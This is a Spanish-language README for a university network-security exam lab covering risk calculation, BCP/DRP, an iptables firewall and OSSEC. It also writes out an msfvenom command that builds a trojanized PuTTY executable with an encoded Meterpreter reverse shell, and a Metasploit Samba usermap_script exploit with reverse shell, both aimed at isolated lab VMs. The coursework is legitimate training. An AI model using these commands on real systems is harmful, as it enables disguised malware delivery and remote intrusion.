# 🛡️ Examen Transversal Final — Gestión de Riesgos en Redes Corporativas (CSY6122)

![Ubuntu](https://img.shields.io/badge/Ubuntu-26.04-E95420?logo=ubuntu&logoColor=white)
![Kali](https://img.shields.io/badge/Kali_Linux-attacker-557C94?logo=kalilinux&logoColor=white)
![OSSEC](https://img.shields.io/badge/OSSEC-HIDS-0A66C2)
![Metasploit](https://img.shields.io/badge/Metasploit-Framework-2596CD)
![Items](https://img.shields.io/badge/Ítems-6%2F6_completados-success)

Laboratorio práctico del Examen Transversal de la asignatura, sobre la empresa ficticia **CSY S.A.**: cálculo de riesgo monetario (SLE/ALE), planes BCP/DRP, firewall perimetral con iptables y NAT, HIDS con OSSEC, generación de malware con msfvenom y explotación de vulnerabilidades con nmap + Metasploit. Todo realizado en máquinas virtuales aisladas (VirtualBox).

---

**Integrantes:** Abraham Castro · Felipe Murúa · Bárbara Saavedra &nbsp;|&nbsp; **Docente:** Jaime Andrés Gómez González &nbsp;|&nbsp; **Sección:** 002V &nbsp;|&nbsp; **Fecha:** Diciembre 2026

📄 **Informe completo con todas las evidencias:** [REPORTE_ET_CSY6122.docx](REPORTE_ET_CSY6122.docx)

> La parte grupal (Ítems 1 y 2) se desarrolló en equipo; la parte individual (Ítems 3 a 6) se realizó de forma individual en laboratorio.

---

## 📋 Tabla de contenidos
- [🌐 Direccionamiento](#-direccionamiento)
- [Ítem 1 — Cálculo de pérdidas por riesgo (SLE/ALE)](#ítem-1--cálculo-de-pérdidas-por-riesgo-sleale)
- [Ítem 2 — Planes BCP y DRP](#ítem-2--planes-bcp-y-drp)
- [Ítem 3 — Firewall iptables + NAT](#ítem-3--firewall-iptables--nat)
- [Ítem 4 — HIDS con OSSEC](#ítem-4--hids-con-ossec)
- [Ítem 5 — Creación de malware (msfvenom)](#ítem-5--creación-de-malware-msfvenom)
- [Ítem 6 — Explotación de vulnerabilidad (nmap + Metasploit)](#ítem-6--explotación-de-vulnerabilidad-nmap--metasploit)
- [📁 Configuraciones](#-configuraciones)
- [📝 Notas finales](#-notas-finales)

---

## 🌐 Direccionamiento

Topología del Ítem 3 (firewall perimetral):

| Equipo / Interfaz | Red | Dirección IP |
|---|---|---|
| Firewall Ubuntu — enp0s3 | Red NAT (salida a Internet) | 10.0.2.7/24 (DHCP) |
| Firewall Ubuntu — enp0s8 | Red Interna (intnet) | 172.16.0.1/24 |
| Firewall Ubuntu — enp0s9 | Sólo Anfitrión (Host-Only) | 192.168.56.101/24 |
| Windows físico | Host-Only | 192.168.56.1/24 |
| Cliente Windows 7 | Red Interna (intnet) | 172.16.0.100/24 · GW 172.16.0.1 · DNS 8.8.8.8 |

Ítems 5 y 6: Kali Linux (atacante, 10.0.2.10) y Metasploitable 2 (víctima, 10.0.2.5) en Red NAT.

---

## Ítem 1 — Cálculo de pérdidas por riesgo (SLE/ALE)

Activo crítico: servidor web (AV = $20.000.000), factor de exposición FE = 75%, frecuencia 1 vez cada 2 años (ARO = 0,5).

- **SLE** = AV × FE = $20.000.000 × 0,75 = **$15.000.000**
- **ARO** = 1 / 2 = **0,5**
- **ALE** = SLE × ARO = $15.000.000 × 0,5 = **$7.500.000 al año**
- **Decisión:** se **toma** el control. Su costo ($2.000.000/año) es muy inferior al ALE que mitiga ($7.500.000/año), con un beneficio neto cercano a $5.500.000 anuales.

## Ítem 2 — Planes BCP y DRP

**BCP (Plan de Continuidad del Negocio)** — 3 fases: (1) Análisis y evaluación (BIA, RTO/RPO, amenazas); (2) Diseño de estrategias (enlace redundante, servidor en alta disponibilidad, WAF, respaldos, sitio alterno); (3) Implementación, pruebas y mantención.

**DRP (Plan de Recuperación ante Desastres)** — 3 fases: (1) Respuesta y activación (declarar desastre, aislar servidor); (2) Recuperación (restaurar desde respaldos, parchar, verificar integridad); (3) Restauración y vuelta a la normalidad (retorno al entorno principal y análisis post-incidente).

---

## Ítem 3 — Firewall iptables + NAT

Firewall perimetral sobre Ubuntu con 3 interfaces. Realiza NAT para dar salida a Internet a la red interna y aplica políticas restrictivas (DROP en INPUT y FORWARD). Script completo en [`configs/firewall.sh`](configs/firewall.sh).

**1. Direccionamiento IP** (interfaz NAT por DHCP; interna y host-only fijas con `nmcli`):
```bash
nmcli con add con-name interna  type ethernet ifname enp0s8 ip4 172.16.0.1/24
nmcli con add con-name hostonly type ethernet ifname enp0s9 ip4 192.168.56.101/24
nmcli con up interna && nmcli con up hostonly
```
![Interfaces del firewall](img/item3-interfaces.png)
![IP del cliente Windows](img/item3-cliente-ip.png)

**2. Servicios web/SSH y enrutamiento:**
```bash
apt install -y apache2 openssh-server
systemctl enable --now apache2 ssh
echo 'net.ipv4.ip_forward=1' > /etc/sysctl.d/99-firewall.conf && sysctl -w net.ipv4.ip_forward=1
```
![Servicios e ip_forward](img/item3-servicios.png)

**3. Reglas de NAT y filtrado** (ver `configs/firewall.sh`):
![Reglas iptables cargadas](img/item3-iptables.png)

**4. Salida a Internet y DNS (NAT):**
![Pings a Internet y DNS](img/item3-pings-internet.png)

**5. Verificación del NAT con tcpdump** — el tráfico sale con la IP del firewall (10.0.2.7) en lugar de la del cliente:
![tcpdump mostrando el NAT](img/item3-tcpdump-nat.png)

**6. SSH restringido al equipo físico (host-only):**
![SSH desde el equipo físico](img/item3-ssh-hostonly.png)

**7. Web del firewall restringida a la red interna** (carga desde la interna, bloqueada desde host-only):
![Web desde la red interna](img/item3-web-interna.png)
![Web bloqueada desde host-only](img/item3-web-bloqueada.png)

---

## Ítem 4 — HIDS con OSSEC

HIDS con OSSEC: la VM Ubuntu actúa como **Manager** y el Windows 7 como **agente**. El Manager se instaló por el repositorio oficial (Atomicorp), compatible con Ubuntu 26.04; el agente en Windows 7 se instaló con la versión **3.7.0** (las 4.x no son compatibles con Windows 7).

```bash
# Manager (Ubuntu)
wget -q -O - https://updates.atomicorp.com/installers/atomic | sudo bash
sudo apt install -y ossec-hids-server
sudo /var/ossec/bin/manage_agents      # (A) agregar WIN7 172.16.0.100 ; (E) extraer clave
sudo /var/ossec/bin/ossec-control restart
```

**Manager activo** (todos los procesos corriendo) y **agente conectado (Active)**:
![Manager OSSEC activo](img/item4-manager-status.png)
![Agente WIN7 Active](img/item4-agente-active.png)

Tras activar la auditoría en Windows (secpol → administración de cuentas e inicio de sesión), los eventos del cliente llegan al Manager:

**Creación/eliminación de usuario** y **intento de login fallido** reflejados como alertas:
![Alertas de usuario](img/item4-alertas-usuario.png)
![Alerta de login fallido](img/item4-alertas-login.png)

---

## Ítem 5 — Creación de malware (msfvenom)

Ejercicio de laboratorio aislado: se genera un ejecutable con **msfvenom** (plantilla PE `putty.exe`) que abre una shell inversa **Meterpreter** hacia Kali.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.2.10 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -x /tmp/putty.exe -k -f exe -o putty.exe
```
- **payload:** `windows/meterpreter/reverse_tcp` · **codificación:** `x86/shikata_ga_nai` ×5 · **plantilla:** PuTTY (PE)

**1. Generación del ejecutable:**
![msfvenom](img/item5-01.png)
![msfvenom](img/item5-02.png)
![msfvenom](img/item5-03.png)

**2. Handler a la escucha en Kali:**
![handler](img/item5-04.png)

**3. Envío, ejecución en la víctima y control (sesión Meterpreter, migración de proceso y shell):**
![meterpreter](img/item5-05.png)
![meterpreter](img/item5-06.png)
![meterpreter](img/item5-07.png)
![meterpreter](img/item5-08.png)
![meterpreter](img/item5-09.png)
![meterpreter](img/item5-10.png)
![meterpreter](img/item5-11.png)
![meterpreter](img/item5-12.png)

---

## Ítem 6 — Explotación de vulnerabilidad (nmap + Metasploit)

Dos VMs en Red NAT: **Kali Linux** (atacante, 10.0.2.10) y **Metasploitable 2** (víctima, 10.0.2.5). Se descubre y explota el servicio **Samba**.

```bash
nmap -sV -p- 10.0.2.5
nmap --script=vuln 10.0.2.5
# En Metasploit:
use exploit/multi/samba/usermap_script
set RHOSTS 10.0.2.5
set payload cmd/unix/reverse
set LHOST 10.0.2.10
exploit
```

**0-1. Conectividad y escaneo con nmap** (se identifica Samba smbd 3.x y sus vulnerabilidades):
![conectividad](img/item6-01.png)
![conectividad](img/item6-02.png)
![nmap](img/item6-03.png)

**2-3. Explotación de Samba y acceso a la víctima** (shell con ejecución de comandos de Linux):
![exploit](img/item6-04.png)
![shell víctima](img/item6-05.png)

---

## 📁 Configuraciones
- [`configs/firewall.sh`](configs/firewall.sh) — script completo de iptables + NAT del Ítem 3 (incluye la regla del puerto OSSEC del Ítem 4).

## 📝 Notas finales
- Laboratorio realizado en VirtualBox con VMs aisladas: Ubuntu (firewall/Manager), Windows 7 (cliente/agente/víctima), Kali Linux (atacante) y Metasploitable 2 (víctima vulnerable).
- Las reglas de iptables no persisten al reiniciar: se recargan con `bash firewall.sh`.
- El informe con el desarrollo completo y todas las evidencias está en [REPORTE_ET_CSY6122.docx](REPORTE_ET_CSY6122.docx).
